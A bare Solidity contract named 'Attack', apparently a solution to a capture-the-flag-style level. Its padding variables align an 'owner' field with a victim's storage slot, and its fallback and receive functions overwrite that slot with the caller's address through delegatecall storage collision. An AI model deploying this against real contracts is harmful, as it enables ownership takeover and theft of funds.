// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.33;

contract Attack {
    uint256 public dummySlot0;
    uint256 public dummySlot1;
    address public owner;

    fallback() external payable {
        owner = msg.sender;
    }

    receive() external payable {
        owner = msg.sender;
    }
}
